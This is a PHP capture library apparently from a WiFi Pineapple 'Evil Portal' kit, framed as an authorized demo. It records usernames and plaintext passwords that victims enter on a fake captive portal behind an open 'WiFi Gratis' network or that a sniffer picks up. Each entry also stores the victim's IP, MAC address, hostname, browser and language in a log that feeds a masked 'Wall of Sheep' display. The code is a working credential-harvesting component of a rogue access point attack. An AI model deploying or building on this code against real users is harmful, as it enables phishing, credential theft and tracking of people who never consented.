<?php
/**
 * RF5 WolfLab - WiFi Pineapple Mark VII edition.
 * Shared capture library for the Evil Portal, the passive sniffer and the Wall.
 *
 * Append-only JSON-lines store shared by every component. On OpenWrt /tmp is a
 * tmpfs (RAM): fast and wiped on reboot, which suits an authorized, short-lived
 * demo. Point WOLF_LOG at /root/wolflab/ instead if you need it to survive a
 * reboot. The full password, MAC, hostname and raw User-Agent live only in this
 * file on the Pineapple; the public Wall never serves them in clear.
 */

if (!defined('WOLF_DIR'))    define('WOLF_DIR', '/tmp/wolflab');
if (!defined('WOLF_LOG'))    define('WOLF_LOG', WOLF_DIR . '/sheep.jsonl');
if (!defined('WOLF_SEQ'))    define('WOLF_SEQ', WOLF_DIR . '/seq');
if (!defined('WOLF_LEASES')) define('WOLF_LEASES', '/tmp/dhcp.leases'); // dnsmasq on the MK7
if (!defined('WOLF_SSID'))   define('WOLF_SSID', 'WiFi Gratis');        // label shown on the Wall

function wolf_dir() {
    if (!is_dir(WOLF_DIR)) { @mkdir(WOLF_DIR, 0755, true); }
}

/** Client IP of the current HTTP request. */
function wolf_client_ip() {
    foreach (array('HTTP_X_FORWARDED_FOR', 'REMOTE_ADDR') as $k) {
        if (!empty($_SERVER[$k])) {
            $ip = trim(explode(',', $_SERVER[$k])[0]);
            if (filter_var($ip, FILTER_VALIDATE_IP)) { return $ip; }
        }
    }
    return '';
}

/**
 * Resolve an IP to {mac, hostname} from the dnsmasq lease file.
 * Line format: <expiry> <mac> <ip> <hostname> <clientid>
 */
function wolf_lease_lookup($ip) {
    $out = array('mac' => '', 'hostname' => '');
    if ($ip === '' || !is_readable(WOLF_LEASES)) { return $out; }
    $lines = @file(WOLF_LEASES, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
    if (!$lines) { return $out; }
    foreach ($lines as $line) {
        $p = preg_split('/\s+/', trim($line));
        if (count($p) >= 4 && $p[2] === $ip) {
            $out['mac'] = strtolower($p[1]);
            $out['hostname'] = ($p[3] === '*') ? '' : $p[3];
            break;
        }
    }
    return $out;
}

/** Locally-administered bit => the device randomized its MAC. */
function wolf_mac_random($mac) {
    $mac = str_replace(array(':', '-'), '', (string)$mac);
    if (strlen($mac) < 2) { return false; }
    return (hexdec(substr($mac, 0, 2)) & 0x02) !== 0;
}

/** Coarse device/OS/browser from a User-Agent. Mirrors the host panel logic. */
function wolf_parse_ua($ua) {
    $u = strtolower((string)$ua);
    $has = function ($needles) use ($u) {
        foreach ((array)$needles as $n) { if (strpos($u, $n) !== false) { return true; } }
        return false;
    };
    if ($has('ipad') || $has('tablet') || ($has('android') && !$has('mobile'))) { $device = 'Tablet'; }
    elseif ($has(array('iphone', 'ipod', 'android', 'mobile', 'windows phone')))  { $device = 'Celular'; }
    elseif ($has(array('windows nt', 'macintosh', 'mac os x', 'cros', 'x11', 'linux'))) { $device = 'PC'; }
    else { $device = ''; }

    if ($has(array('iphone', 'ipad', 'ipod', 'cpu os'))) { $os = 'iOS'; }
    elseif ($has('android'))     { $os = 'Android'; }
    elseif ($has('windows nt'))  { $os = 'Windows'; }
    elseif ($has('cros'))        { $os = 'ChromeOS'; }
    elseif ($has(array('mac os x', 'macintosh'))) { $os = 'macOS'; }
    elseif ($has('linux'))       { $os = 'Linux'; }
    else { $os = ''; }

    if ($has(array('edg/', 'edgios', 'edga')))   { $browser = 'Edge'; }
    elseif ($has(array('opr/', 'opera')))        { $browser = 'Opera'; }
    elseif ($has('samsungbrowser'))              { $browser = 'Samsung Internet'; }
    elseif ($has(array('firefox', 'fxios')))     { $browser = 'Firefox'; }
    elseif ($has('crios') || ($has('chrome') && !$has('chromium'))) { $browser = 'Chrome'; }
    elseif ($has('safari'))                      { $browser = 'Safari'; }
    else { $browser = ''; }

    return array('device' => $device, 'os' => $os, 'browser' => $browser);
}

/** Public badge, e.g. "Celular . iOS . es-GT". Never contains MAC/UA/hostname. */
function wolf_device_badge($ua, $lang = '') {
    $p = wolf_parse_ua($ua);
    $parts = array();
    foreach (array($p['device'], $p['os']) as $x) { if ($x !== '') { $parts[] = $x; } }
    $lang = trim(explode(',', (string)$lang)[0]);
    if ($lang !== '') { $parts[] = $lang; }
    return implode(" \u{00B7} ", $parts);
}

/** DEFCON-style mask: first character, then bullets. */
function wolf_mask($s) {
    $s = (string)$s;
    if ($s === '') { return ''; }
    $n = function_exists('mb_strlen') ? mb_strlen($s) : strlen($s);
    $first = function_exists('mb_substr') ? mb_substr($s, 0, 1) : substr($s, 0, 1);
    return $first . str_repeat("\u{2022}", max(0, min($n - 1, 9)));
}

/** Keep printable text, bound the length; guarantees valid JSON. */
function wolf_sanitize($s, $max) {
    $s = (string)$s;
    $s = preg_replace('/[\x00-\x1F\x7F]/u', '', $s);
    if ($s === null) { $s = ''; }
    $s = trim($s);
    return function_exists('mb_substr') ? mb_substr($s, 0, $max) : substr($s, 0, $max);
}

/** Monotonic sheep counter, shared across components. */
function wolf_next_seq() {
    wolf_dir();
    $n = 1;
    $fp = @fopen(WOLF_SEQ, 'c+');
    if ($fp) {
        if (flock($fp, LOCK_EX)) {
            $cur = (int)stream_get_contents($fp);
            $n = $cur + 1;
            rewind($fp); ftruncate($fp, 0); fwrite($fp, (string)$n); fflush($fp);
            flock($fp, LOCK_UN);
        }
        fclose($fp);
    }
    return $n;
}

/**
 * Enrich and persist one capture. $fields: username, password, source
 * ('portal'|'sniff'), site, ssid. Returns the stored record.
 */
function wolf_capture($fields) {
    wolf_dir();
    $ip    = wolf_client_ip();
    $lease = wolf_lease_lookup($ip);
    $ua    = isset($_SERVER['HTTP_USER_AGENT']) ? $_SERVER['HTTP_USER_AGENT'] : '';
    $lang  = isset($_SERVER['HTTP_ACCEPT_LANGUAGE']) ? $_SERVER['HTTP_ACCEPT_LANGUAGE'] : '';

    $rec = array(
        'ts'         => date('c'),
        'seq'        => wolf_next_seq(),
        'source'     => isset($fields['source']) ? $fields['source'] : 'portal',
        'site'       => wolf_sanitize(isset($fields['site']) ? $fields['site'] : (isset($_SERVER['HTTP_HOST']) ? $_SERVER['HTTP_HOST'] : ''), 64),
        'username'   => wolf_sanitize(isset($fields['username']) ? $fields['username'] : '', 64),
        'password'   => wolf_sanitize(isset($fields['password']) ? $fields['password'] : '', 64),
        'ip'         => $ip,
        'mac'        => $lease['mac'],
        'mac_random' => wolf_mac_random($lease['mac']),
        'hostname'   => wolf_sanitize($lease['hostname'], 48),
        'ua'         => wolf_sanitize($ua, 180),
        'lang'       => wolf_sanitize(trim(explode(',', $lang)[0]), 24),
        'ssid'       => wolf_sanitize(isset($fields['ssid']) ? $fields['ssid'] : WOLF_SSID, 48),
    );

    $fp = @fopen(WOLF_LOG, 'a');
    if ($fp) {
        if (flock($fp, LOCK_EX)) {
            fwrite($fp, json_encode($rec, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES) . "\n");
            flock($fp, LOCK_UN);
        }
        fclose($fp);
    }
    return $rec;
}

/** Read the last $limit records (newest first) for the Wall / operator view. */
function wolf_recent($limit = 60) {
    if (!is_readable(WOLF_LOG)) { return array(); }
    $lines = @file(WOLF_LOG, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
    if (!$lines) { return array(); }
    $lines = array_slice($lines, -$limit);
    $out = array();
    foreach ($lines as $line) {
        $r = json_decode($line, true);
        if (is_array($r)) { $out[] = $r; }
    }
    return array_reverse($out);
}
